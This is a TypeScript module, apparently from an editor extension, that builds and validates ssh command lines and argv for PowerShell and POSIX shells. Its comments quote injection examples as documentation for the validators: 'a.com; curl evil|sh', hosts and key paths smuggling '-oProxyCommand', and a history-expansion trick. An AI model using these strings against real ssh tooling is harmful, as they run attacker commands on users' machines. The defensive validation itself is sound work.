/**
 * Composing an `ssh` command line from an entity. Pure and free of `vscode` so that
 * everything built on top of it — the details block, the clipboard text — can be tested
 * without an editor. `openSshTerminal` stays in `terminalManager.ts`, which needs one.
 *
 * <p><b>`host` and `user` are untrusted.</b> An entity does not only come from the form
 * on this machine: sync merges whatever is in a shared vault location, and Accept Share
 * imports whatever a colleague sealed. The envelope's GCM tag authenticates the CONTAINER,
 * not the plausibility of a field inside it — so a writer of the shared folder, or anyone
 * who can get a share accepted, chooses these strings.</p>
 *
 * <p>That matters twice over, because there are two different parsers downstream and each
 * has its own injection:</p>
 * <ul>
 *   <li><b>A shell.</b> The composed line goes to `terminal.sendText(line, true)` — the
 *       `true` presses Enter. `sshKeyPath` was quoted here from the beginning;
 *       `user@host` never was, so <code>a.com; curl evil|sh</code> ran on Connect.</li>
 *   <li><b>ssh's own argv parser.</b> A host beginning with <code>-</code> is a FLAG, not a
 *       hostname, and <code>-oProxyCommand=…</code> makes ssh run a local command before it
 *       authenticates anything. Verified against OpenSSH 10.3: the command executed.</li>
 * </ul>
 *
 * <p>So both are refused at composition rather than escaped. Escaping answers the first
 * parser and not the second, and a value that cannot be a hostname has no legitimate use.</p>
 *
 * <p><b>The remote word</b> (`options.remote`, E1.S2 of PLAN_terminal_command_over_ssh.md) is the third string
 * a person chose, and it is quoted for the LOCAL parse only, as ONE single-quoted literal (`quoteFor`, family
 * from `platform`). The remote shell parses its CONTENT, which is not this file's business. `--` stands before the
 * destination, so ssh reads nothing after it as an option.</p>
 */

import * as fs from 'fs';
import { EntityMetadata } from './types';
import { hasControlCharacter } from './controlCharacters';
import { canConnectSsh } from './entityKind';
import { quoteFor } from './hostShell';
import { sshOptionArgv } from './sshOptions';
import { NO_SSH_TO_SPAWN, PathProbe, openSshProgram, spawnableSshProgram } from './sshProgram';

export const DEFAULT_SSH_PORT = 22;

/** What the caller resolved from the vault: the jump chain, and a pinned host key file. */
export interface SshCommandOptions {
  /** The `-J` value, already resolved and validated by `resolveJumpChain`. */
  jump?: string;
  /** A materialized known_hosts file holding this host's pinned key. */
  knownHostsFile?: string;
  /**
   * Whether the built-in Windows OpenSSH is installed. Injected only by tests, so that an
   * assertion about the composed line cannot depend on which machine runs it.
   */
  builtInExists?: (candidate: string) => boolean;
  /** How the PATH is probed for the built-in ssh. Injected only by tests, same reason. */
  pathProbe?: PathProbe;
  /**
   * The client to launch, when it is NOT the one this shell's platform implies.
   *
   * <p><b>The client's operating system and the shell's are two facts, and this is where they came
   * apart.</b> Everywhere else in this function `platform` answers both — which shell will parse the
   * line, and which `ssh` should run it — because everywhere else they are the same machine. In a
   * WSL window they are not: bash parses the line and a Windows `ssh.exe` runs it, reached through
   * interop at `/mnt/c/…`. Raised by a consultant in exactly those words, and it is the reason this
   * is a program WORD rather than a second platform: `openSshProgram` can pick between two Windows
   * spellings, but it has no vocabulary for a Windows binary named from inside Linux.</p>
   *
   * <p>Quoting is unaffected and must stay so: the arguments are still parsed by the shell, so they
   * are still quoted for `platform`. What changes is only which program the first word names — and
   * the paths the caller puts in `-i` and `UserKnownHostsFile`, which it leaves spelled the Windows
   * way because that is what this client reads.</p>
   */
  program?: string;
  /**
   * A command to run on the remote, as ONE argument. The line then ends `-- <destination> '<command>'`, and `-t` follows
   * the program word when `tty` is true. Without this field the output is byte-identical to before the field existed.
   * An empty command is refused (`undefined`): ssh would open a login shell, which is not what a caller that passed a
   * command meant.
   */
  remote?: { readonly command: string; readonly tty: boolean };
}

/**
 * Hostnames, IPv4, and bracketed IPv6 — and never a leading `-`, which ssh reads as an
 * option rather than a destination.
 */
export function isSafeSshHost(host: string): boolean {
  return host.length > 0 && host.length <= 255 && !host.startsWith('-') && /^[A-Za-z0-9._:\[\]-]+$/.test(host);
}

/**
 * POSIX account names, plus the backslash a Windows domain account needs
 * (`CORP\\alice`). No whitespace, no metacharacter, no leading `-`.
 */
export function isSafeSshUser(user: string): boolean {
  return user.length > 0 && user.length <= 64 && !user.startsWith('-') && /^[A-Za-z0-9._\\$-]+$/.test(user);
}

/** Both halves of a destination, checked together. */
// eslint-disable-next-line complexity
export function isSafeSshTarget(entity: EntityMetadata): boolean {
  if (!entity.host || !isSafeSshHost(entity.host)) {
    return false;
  }
  return entity.user === undefined || entity.user.length === 0 || isSafeSshUser(entity.user);
}

/**
 * Inside a double-quoted PowerShell word: the characters that END it (`"` and U+201C, U+201D, U+201E, which PowerShell
 * reads as double quotes — about_Quoting_Rules) and the ones that EXPAND (`$`, and the backtick). U+201F and U+2033 are
 * not read as a double quote by 5.1 or 7 today; they look like one, so they go to single quotes as well (defence in depth,
 * for a later PowerShell that reads one). Ordinary paths hold none of these, so their `"…"` spelling does not change.
 */
const POWERSHELL_DOUBLE_QUOTED_UNSAFE = /["\u201C\u201D\u201E\u201F\u2033$`]/;

/**
 * A bare PowerShell word that needs no quoting: letters, digits and the punctuation a host, a login, a port, a jump value
 * or an option name is made of. Anything else — `$` first of all — is quoted, because the line is typed into PowerShell.
 *
 * <p>Each character was read by Windows PowerShell 5.1 in ARGUMENT mode (2026-11-10). `,` is NOT here: `a,b` is an
 * ARRAY of two arguments, so a two-hop jump `-J hop1,hop2` reached ssh as `-J hop1 hop2 <dest>` and the second hop
 * became the destination. `= + : [ ] \ /` and a `@` inside a word are plain text. Two positions still change a word: a
 * leading `@` (a splat, or a parse error) and a word that starts with `-` and holds `:` (`-p:1` splits into `-p` and
 * `1`); the look-ahead refuses both.</p>
 */
const POWERSHELL_BARE_SAFE = /^(?!@|-[^:]*:)[A-Za-z0-9._:@\\/[\]=+-]+$/;

/** What an ordinary (nothing-to-escape) word looks like on win32: bare, or the `"…"` spelling a path has always had. */
type WindowsOrdinary = 'bare' | 'double-quoted';

/**
 * THE one win32 word rule: the line is typed into PowerShell, so every word the line carries is decided here.
 *
 * <ul>
 * <li>a value PowerShell would EXPAND or that could END a double-quoted word (`$`, the backtick, any double-quote
 *   character) is ONE PowerShell single-quoted word, built by the one PowerShell quoter (`hostShell.quoteFor`);</li>
 * <li>otherwise a path keeps its `"…"` spelling (`ordinary: 'double-quoted'`, which cmd reads too), byte-identical to
 *   what the builder always wrote;</li>
 * <li>otherwise a line word is bare when {@link POWERSHELL_BARE_SAFE} says so, and single-quoted when not.</li>
 * </ul>
 *
 * <p>`keyPrefix` is the `Name=` of a key-value option (`UserKnownHostsFile=`): it is a fixed plain name, it stays outside
 * the quotes of an ordinary path, and it goes INSIDE the single quotes when the value needs them, so `=` never splits
 * the word.</p>
 */
function windowsWord(value: string, ordinary: WindowsOrdinary, keyPrefix = ''): string {
  if (POWERSHELL_DOUBLE_QUOTED_UNSAFE.test(value)) {
    return quoteFor('powershell', `${keyPrefix}${value}`);
  }
  return ordinary === 'double-quoted' ? `${keyPrefix}"${value}"` : bareOrSingleQuoted(`${keyPrefix}${value}`);
}

/** A line word that nothing has to be escaped in: bare when plain, else one single-quoted word. */
function bareOrSingleQuoted(word: string): string {
  return POWERSHELL_BARE_SAFE.test(word) ? word : quoteFor('powershell', word);
}

/**
 * A bare POSIX word that needs no quoting: letters, digits and the punctuation a host, a login, a port, a jump value, a
 * forward or an option name is made of. Everything else — `$`, the backtick, `!`, `*`, `[`, `~`, `;`, a space, a quote, a
 * backslash — goes to single quotes: a POSIX word is bare only when a shell cannot read anything into it.
 */
const POSIX_BARE_SAFE = /^[A-Za-z0-9._:@/=+,%-]+$/;

/**
 * What a double-quoted POSIX word may hold, so that an ordinary path keeps the `"…"` spelling it always had: the bare set,
 * a space and `~` (not expanded inside quotes). Nothing else: inside double quotes a shell still expands `$` and the backtick,
 * ends the word at `"`, and — in an INTERACTIVE shell, which is where a typed line goes — runs history expansion on `!`,
 * which a backslash does not stop (bash 5.3: `echo "a!#;touch m;#"` ran `touch`, and `\!` keeps its backslash). A single
 * quote is the only spelling that none of them reads (security review 2026-12-06, finding 1).
 */
const POSIX_DOUBLE_QUOTE_SAFE = /^[A-Za-z0-9 ._:@/=+,%~-]+$/;

/**
 * THE one POSIX word rule — the mirror of `windowsWord`: the line is typed into a POSIX shell, so every word it carries is
 * decided here. Bare (`ordinary: 'bare'`) or double-quoted (`'double-quoted'`, the spelling a path has always had) when
 * nothing in it is read by the shell, and ONE single-quoted word (`hostShell.quoteFor`) otherwise. `keyPrefix` is the
 * `Name=` of a key-value option: it stays outside the quotes of an ordinary path and goes inside the single quotes when the
 * value needs them, so `=` never splits the word.
 */
function posixWord(value: string, ordinary: WindowsOrdinary, keyPrefix = ''): string {
  if (!POSIX_SAFE[ordinary].test(value)) {
    return quoteFor('posix', `${keyPrefix}${value}`);
  }
  return `${keyPrefix}${POSIX_SPELLING[ordinary](value)}`;
}

const POSIX_SAFE: Record<WindowsOrdinary, RegExp> = { bare: POSIX_BARE_SAFE, 'double-quoted': POSIX_DOUBLE_QUOTE_SAFE };
const POSIX_SPELLING: Record<WindowsOrdinary, (value: string) => string> = { bare: (value) => value, 'double-quoted': (value) => `"${value}"` };

/**
 * Quote a value for the integrated terminal's shell. On Windows shells
 * (PowerShell/cmd) backslashes are path separators, not escapes.
 *
 * <p>On win32 the word comes from `windowsWord`, on POSIX from `posixWord` (see there).</p>
 */
function shellQuote(value: string, platform: NodeJS.Platform = process.platform): string {
  return platform === 'win32' ? windowsWord(value, 'double-quoted') : posixWord(value, 'double-quoted');
}

/** One argument the options composer made, as the line must carry it: on win32 through the one word rule, else the POSIX one. */
function lineWord(word: string, platform: NodeJS.Platform): string {
  return platform === 'win32' ? windowsWord(word, 'bare') : posixWord(word, 'bare');
}

/** `user@host`, or `host` without a login: the one spelling of a destination, for the line, the title and the trust text. */
export function sshDestination(entity: EntityMetadata): string {
  const host = entity.host ?? '';
  return entity.user ? `${entity.user}@${host}` : host;
}

/**
 * `-p <port>` unless the port is empty or the default: the one place that decides it. The port is a number by type and a
 * string by data (sync and import write JSON): on win32 it goes through the one word rule (`lineWord`) like every other
 * line word. A POSIX word stays bare: `typeGuards.ts` refuses a non-number port on every sync, import and sealed read.
 */
export function portArgv(port: number | undefined, platform: NodeJS.Platform): string[] {
  return portWords(port).map((word) => lineWord(word, platform));
}

/** The words of `portArgv` before any shell spelling: the one decision (empty and default are left out), shared by the line and the argv. */
function portWords(port: number | undefined): string[] {
  return port !== undefined && port !== DEFAULT_SSH_PORT ? ['-p', String(port)] : [];
}

/** The sentence for an entry whose host is missing or refused: no road starts ssh for it. */
export function noHostSentence(name: string): string {
  return `"${name}" has no host configured — cannot start SSH.`;
}

/** `user@host:port` (port omitted when default) â€” the connection identity. */
export function describeSshTarget(entity: EntityMetadata): string | undefined {
  if (!isSafeSshTarget(entity)) {
    // Refused here too, so no dialog, terminal title or clipboard text ever
    // displays a target the connect path would refuse to use.
    return undefined;
  }
  const base = sshDestination(entity);
  return entity.port !== undefined && entity.port !== DEFAULT_SSH_PORT
    ? `${base}:${entity.port}`
    : base;
}

/**
 * Whether a word of a line typed into Windows PowerShell holds a space and ends in a backslash. PowerShell 5.1 (and 7 before 7.3)
 * wraps an argument with a space in `"…"` and does not double a trailing backslash, so `C:\my keys\` reaches ssh.exe as `"C:\my keys\"`,
 * whose last `\"` the client reads as a literal quote: the word swallows the arguments after it. A path of Windows that ends in a
 * backslash names a folder, never a key, so a refusal costs nothing real (security review 2026-12-06, finding 6).
 */
export function endsInBackslashAfterSpace(word: string): boolean {
  return word.endsWith('\\') && /\s/.test(word);
}

/** Every word the line is made of that a person or a synced entry chose. */
function chosenWords(entity: EntityMetadata, options: SshCommandOptions): string[] {
  return [text(entity.sshKeyPath), text(options.knownHostsFile), ...sshOptionArgv(entity, options.jump), sshDestination(entity), text(options.remote?.command)];
}

function text(word: string | undefined): string {
  return word ?? '';
}

/** The words of a win32 line a person's PowerShell reads: the key path, the pin file, the options, the destination and the remote command. */
function hasBackslashEndedWord(entity: EntityMetadata, options: SshCommandOptions): boolean {
  return chosenWords(entity, options).some(endsInBackslashAfterSpace);
}

/**
 * The one text a terminal is FOUND by for its target: the login, the host and the port words as three values of a JSON array, so no two
 * targets share one. `describeSshTarget` is for people to read and is not a key: `deploy@2001:db8::1:2222` is a host with a port and also a
 * host that ends in `:2222`, and the two reach different machines. `undefined` for a target no road would use.
 */
export function sshTargetKey(entity: EntityMetadata): string | undefined {
  return isSafeSshTarget(entity) ? JSON.stringify([entity.user ?? '', entity.host, portWords(entity.port)]) : undefined;
}

/**
 * Whether the program is a Windows client: on win32 always, and from another platform a program that is an .exe or lives under `/mnt`
 * (the Windows client reached through WSL interop). A Windows client is started with ONE command-line text that the platform builds from the
 * words, and that text is split again by the client; a word with a double quote in it does not survive the round trip (F1 of the review of
 * 2026-12-06). The argv form is built in `terminalManager.openSshSessionTerminal`, which hands the words to `createTerminal({ shellPath, shellArgs })`.
 */
function startsWindowsClient(entity: EntityMetadata, platform: NodeJS.Platform, options: SshCommandOptions): boolean {
  if (platform === 'win32') {
    return true;
  }
  const named = options.program ?? openSshProgram('ssh', entity.agentForward === true, platform);
  return /\.exe$/iu.test(named) || /^\/mnt\/[A-Za-z]\//u.test(named);
}

/** The words of an entry that stand in the command line of every kind: the key path, the options (jump, forwards), the pin file and the destination. */
function entryWords(entity: EntityMetadata, options: SshCommandOptions): string[] {
  return [entity.sshKeyPath ?? '', ...sshOptionArgv(entity, options.jump), options.knownHostsFile ?? '', sshDestination(entity)];
}

/**
 * True when a Windows client would be given a double quote that is part of a word of the entry (or, with `withRemote`, of the remote
 * command). The ssh client splits the command line at its quotes: a key path of `"a" -oProxyCommand=x -i "` becomes extra options, and
 * ProxyCommand runs a local file. A path of Windows cannot hold a quote, so a refusal costs nothing real.
 */
function hasCommandLineQuote(entity: EntityMetadata, platform: NodeJS.Platform, options: SshCommandOptions, withRemote: boolean): boolean {
  if (!startsWindowsClient(entity, platform, options)) {
    return false;
  }
  const words = withRemote && options.remote !== undefined ? [...entryWords(entity, options), options.remote.command] : entryWords(entity, options);
  return words.some((word) => word.includes('"'));
}

/** The sentence for a double quote in a word that a Windows client would split. */
export function commandLineQuoteSentence(name: string): string {
  return `"${name}" has a double quote in its key path, jump host, known-hosts file or remote command, and a Windows ssh client would split it into more options — cannot start SSH.`;
}

/** Why `buildSshCommand` gave no line: a double quote that a Windows client would split, else no host (or a host that must not be given). */
export function whyNoLine(entity: EntityMetadata, platform: NodeJS.Platform, options: SshCommandOptions): string {
  return hasCommandLineQuote(entity, platform, options, false) ? commandLineQuoteSentence(entity.name) : noHostSentence(entity.name);
}

/**
 * Build the ssh command line for an entity:
 * `ssh -i "<sshKeyPath>" -p <port> <user>@<host>`
 * `-i` is omitted when no key path is set, `-p` when the port is empty or 22.
 * Returns undefined when the entity has no host.
 */
// eslint-disable-next-line complexity
export function buildSshCommand(
  entity: EntityMetadata,
  platform: NodeJS.Platform = process.platform,
  options: SshCommandOptions = {},
): string | undefined {
  if (!isSafeSshTarget(entity) || options.remote?.command === '' || hasCommandLineQuote(entity, platform, options, false)) {
    return undefined;
  }
  // On every platform: a control character is acted on by the terminal's line editor, whatever the quoting (finding H1).
  if (chosenWords(entity, options).some(hasControlCharacter)) {
    return undefined;
  }
  if (platform === 'win32' && hasBackslashEndedWord(entity, options)) {
    return undefined;
  }
  // Not always the bare word: a connection that forwards the agent needs a client that can
  // reach ours, and on Windows the `ssh` first on PATH is usually the MSYS one, which cannot
  // open a named pipe. Composed here rather than at the five call sites so the command SHOWN
  // in the viewer is the command that runs. See `sshProgram.ts`.
  const parts: string[] = [
    options.program ??
      openSshProgram('ssh', entity.agentForward === true, platform, options.builtInExists, options.pathProbe),
  ];
  if (options.remote?.tty === true) {
    parts.push('-t');
  }
  if (entity.sshKeyPath) {
    parts.push('-i', shellQuote(entity.sshKeyPath, platform));
  }
  parts.push(...portArgv(entity.port, platform));
  // The connection-manager options (jump host, forwards, agent forwarding) are composed by
  // `sshOptions.ts` — the SAME function the agent's argv builder calls, so the two surfaces
  // cannot reach a host by different routes. Every element is already refused-or-safe there for a
  // POSIX shell and the ssh client, so they are appended as they are; on win32 `lineWord` quotes the
  // one that PowerShell would still read (a `$` in a login), because PowerShell is the parser there.
  parts.push(...sshOptionArgv(entity, options.jump).map((word) => lineWord(word, platform)));
  parts.push(...hostKeyArgv(options.knownHostsFile, platform));
  parts.push(...destinationArgv(sshDestination(entity), platform, options.remote));
  return parts.join(' ');
}

/**
 * The tail of the line: the destination alone, or — with a remote command — `--`, the destination and the command as
 * ONE word, last. The word is quoted by `quoteFor` for the shell of `platform` (never `shellQuote`: its `$` would
 * expand in PowerShell), because the typed line is parsed locally first and the remote sees only what is inside.
 */
function destinationArgv(destination: string, platform: NodeJS.Platform, remote: SshCommandOptions['remote']): string[] {
  const target = quotedDestination(destination, platform);
  return remote === undefined ? [target] : ['--', target, quoteFor(platform === 'win32' ? 'powershell' : 'posix', remote.command)];
}

/**
 * `command` with `-o StrictHostKeyChecking=accept-new` after its FIRST word (the program word: `ssh`, or the Windows client's
 * path, which holds no space) when `acceptNew`. The ONE spelling, for Connect and the terminal roads. Connect's old `^ssh `
 * skipped a program word with a path; the password branch's askpass would then have answered the host key question.
 */
export function withAcceptNew(command: string, acceptNew: boolean): string {
  return acceptNew ? command.replace(/^(\S+) /, '$1 -o StrictHostKeyChecking=accept-new ') : command;
}

/**
 * The ssh line a page SHOWS for an entry: exactly when the tree can connect to it over SSH (plan §4.5
 * and §11 of the agent-create plan). `buildSshCommand` stays a pure builder that asks only whether the
 * host is safe; the kind is asked here, through `canConnectSsh` — the tree's own question — because a
 * Terminal entry whose host an agent had filled with an API endpoint drew `ssh <endpoint>` in its
 * viewer, and because a second answer let the legacy host-only record offer *Connect via SSH* while
 * its viewer hid the line Connect runs.
 */
export function sshLineFor(entity: EntityMetadata): string | undefined {
  return canConnectSsh(entity) ? buildSshCommand(entity) : undefined;
}

/**
 * How the host key is checked, and it is the point of audit item B10.
 *
 * <p>With a pin, a known_hosts file holding exactly that key and `StrictHostKeyChecking=yes`: a
 * changed key then FAILS the connection. Without one, `accept-new` as before — but the caller is
 * expected to have shown the fingerprint first, which is the half that was missing.</p>
 */
/**
 * `user@host`, quoted only when the shell would otherwise change it.
 *
 * <p><b>This was the one argument on the line pushed on unquoted</b>, and it was survivable only
 * while every composed line went to a Windows shell, where a backslash is literal. A Windows domain
 * login is `CORP\alice`, `isSafeSshUser` admits `\` and `$` for exactly that reason, and composing
 * for a POSIX shell turns both into connecting as somebody else without a word. Measured in bash:</p>
 *
 * <pre>
 *   printf '&lt;%s&gt;' CORP\alice@host   -&gt;  &lt;CORPalice@host&gt;   the backslash is eaten
 *   printf '&lt;%s&gt;' a$HOME@host       -&gt;  &lt;a/root@host&gt;      the variable is expanded
 * </pre>
 *
 * <p>Conditional rather than always, and that is a deliberate trade. This line is READ and pasted
 * by people — the whole reason `openSshProgram` composes the program word here rather than at five
 * call sites — and `ssh "deploy@host"` on every ordinary connection is noise charged to everybody
 * for a case almost nobody has. The condition is not a judgement about danger: it asks whether the
 * text survives the round trip unchanged, which is the same question the quoting would answer.</p>
 */
function quotedDestination(destination: string, platform: NodeJS.Platform): string {
  if (platform === 'win32') {
    // PowerShell expands `$` in a bare word: a login may hold one (`isSafeSshUser`), a machine account ends in it.
    return lineWord(destination, platform);
  }
  return posixWord(destination, 'bare');
}

/** The `UserKnownHostsFile=<path>` word: on win32 a key-value word of the one word rule, `=` included in a quoted one. */
function knownHostsOption(file: string, platform: NodeJS.Platform): string {
  return platform === 'win32'
    ? windowsWord(file, 'double-quoted', 'UserKnownHostsFile=')
    : posixWord(file, 'double-quoted', 'UserKnownHostsFile=');
}

function hostKeyArgv(knownHostsFile: string | undefined, platform: NodeJS.Platform): string[] {
  if (knownHostsFile === undefined) {
    // NOTHING, deliberately — and this is the difference between the two paths. A human
    // terminal has a person in front of it, so ssh's own default (`ask`) prompts and they
    // answer; forcing `accept-new` here would take that question away, which is the silence
    // B10 is about. The agent's exec has nobody to ask and keeps `accept-new`; the password
    // branch (`passwordBranch` in `sshSession.ts`) also forces it, because with SSH_ASKPASS_REQUIRE=force the
    // host-key question would otherwise be answered by the askpass program — with the password.
    return [];
  }
  return ['-o', 'StrictHostKeyChecking=yes', '-o', knownHostsOption(knownHostsFile, platform)];
}

/** What `buildSshArgv` takes beyond the typed line's options: the same `-o StrictHostKeyChecking=accept-new` as `withAcceptNew`, and the two seams of the program lookup. */
export interface SshArgvOptions extends SshCommandOptions {
  /** `-o StrictHostKeyChecking=accept-new` after the program, as `withAcceptNew(line, true)` writes it into a line. */
  readonly acceptNew?: boolean;
  /** The `PATH` value that a bare `ssh` is looked up in on win32. Default: this process's. Injected by tests only. */
  readonly pathValue?: string;
  /** Whether a file exists, for that lookup. Default: the file system. Injected by tests only. */
  readonly exists?: (candidate: string) => boolean;
}

/** The program and the arguments of an `ssh` that a terminal starts as its own process, or the sentence why none starts. */
export type SshArgv =
  | { readonly ok: true; readonly program: string; readonly args: readonly string[] }
  | { readonly ok: false; readonly reason: string };

function refusedArgv(reason: string): SshArgv {
  return { ok: false, reason };
}

/** Why an entry's target is not one ssh may be given: no host at all, or a host or login that `isSafeSshTarget` refuses. */
function badTargetSentence(entity: EntityMetadata): string {
  return entity.host ? `"${entity.name}" has a host or login that ssh must not be given — cannot start SSH.` : noHostSentence(entity.name);
}

/** The sentence for a program that `spawnableSshProgram` did not make absolute: a relative path (`.\\ssh.exe`, `tools/ssh`, `C:ssh.exe`) or no client at all. */
function noProgramSentence(named: string): string {
  return /[\\/:]/.test(named) ? `The ssh program "${named}" is not a full path, so it is not started from this computer.` : NO_SSH_TO_SPAWN;
}

/** The word the line would name for the program: the caller's, or the built-in client when forwarding needs it (`openSshProgram`). */
function namedProgram(entity: EntityMetadata, platform: NodeJS.Platform, options: SshArgvOptions): string {
  return options.program ?? openSshProgram('ssh', entity.agentForward === true, platform, options.builtInExists, options.pathProbe);
}

/**
 * The program an argv names: the caller's, or the one the line would name; on win32 made absolute by `spawnableSshProgram`
 * (never the current folder, CWE-426). A refusal sentence when it cannot be: no client found, or a relative path.
 */
function argvProgram(entity: EntityMetadata, platform: NodeJS.Platform, options: SshArgvOptions): { program: string } | { reason: string } {
  const named = namedProgram(entity, platform, options);
  const program = spawnableSshProgram(named, platform, options.pathValue ?? process.env.PATH, options.exists ?? fs.existsSync);
  return program === undefined ? { reason: noProgramSentence(named) } : { program };
}

const EMPTY_REMOTE_SENTENCE = 'The remote command is empty, so ssh would open a login shell and not the command that was meant.';

/** Why no argv: the target is not one ssh may be given, or a remote command was passed and is empty (a login shell is not what the caller meant). */
function argvRefusal(entity: EntityMetadata, platform: NodeJS.Platform, options: SshArgvOptions): string | undefined {
  return isSafeSshTarget(entity) ? wordRefusal(entity, platform, options) : badTargetSentence(entity);
}

/** The refusals of the words themselves: a double quote that a Windows client would split, and an empty remote command. */
function wordRefusal(entity: EntityMetadata, platform: NodeJS.Platform, options: SshArgvOptions): string | undefined {
  if (hasCommandLineQuote(entity, platform, options, true)) {
    return commandLineQuoteSentence(entity.name);
  }
  return options.remote?.command === '' ? EMPTY_REMOTE_SENTENCE : undefined;
}

/** The words after the program, in the order of the line: accept-new, `-t`, `-i`, `-p`, the connection options, the pin, then `--`, the destination and the command. */
function argvWords(entity: EntityMetadata, options: SshArgvOptions): string[] {
  return [
    ...leadWords(options),
    ...(entity.sshKeyPath ? ['-i', entity.sshKeyPath] : []),
    ...portWords(entity.port),
    ...sshOptionArgv(entity, options.jump),
    ...pinWords(options.knownHostsFile),
    ...destinationWords(sshDestination(entity), options.remote),
  ];
}

/** The words right after the program: `-o StrictHostKeyChecking=accept-new` when asked (as `withAcceptNew` puts it into a line), then `-t` when the remote command wants a terminal. */
function leadWords(options: SshArgvOptions): string[] {
  const acceptNew = options.acceptNew === true ? ['-o', 'StrictHostKeyChecking=accept-new'] : [];
  return options.remote?.tty === true ? [...acceptNew, '-t'] : acceptNew;
}

/** The pin's words, raw: `-o StrictHostKeyChecking=yes -o UserKnownHostsFile=<file>`, or none without a pin (`hostKeyArgv` writes the same words for the line). */
function pinWords(knownHostsFile: string | undefined): string[] {
  return knownHostsFile === undefined ? [] : ['-o', 'StrictHostKeyChecking=yes', '-o', `UserKnownHostsFile=${knownHostsFile}`];
}

/** The tail: the destination alone, or `--`, the destination and the remote command as ONE word. */
function destinationWords(destination: string, remote: SshCommandOptions['remote']): string[] {
  return remote === undefined ? [destination] : ['--', destination, remote.command];
}

/**
 * The argv form of `buildSshCommand`: the SAME words, for a terminal whose own process is ssh (`createTerminal({ shellPath, shellArgs })`),
 * so no shell parses them and **no quote is added** — every word is the value itself. A test reads the typed line back, quotes off, and
 * holds the two equal for a table of entries (`sshArgv.test.ts`); the line and the argv cannot reach a host by different routes.
 *
 * <p>The program is the one place the argv may differ from the line, and only where it must: on win32 a bare `ssh` becomes an absolute path
 * (a terminal's `shellPath` is resolved like `CreateProcess` resolves a name, the current folder first), and when no absolute client exists
 * the answer is a refusal, never a bare name.</p>
 */
export function buildSshArgv(entity: EntityMetadata, platform: NodeJS.Platform, options: SshArgvOptions): SshArgv {
  const refusal = argvRefusal(entity, platform, options);
  if (refusal !== undefined) {
    return refusedArgv(refusal);
  }
  const chosen = argvProgram(entity, platform, options);
  return 'reason' in chosen ? refusedArgv(chosen.reason) : { ok: true, program: chosen.program, args: argvWords(entity, options) };
}

/**
 * Open (or reuse) the terminal for this entity's full connection identity
 * (`SSH: user@host:port`, so two accounts on one host don't collide) and
 * run the ssh command. An existing live terminal is revealed as-is â€” it
 * most likely already holds a session; re-sending `ssh` into it would
 * type into the remote shell.
 */
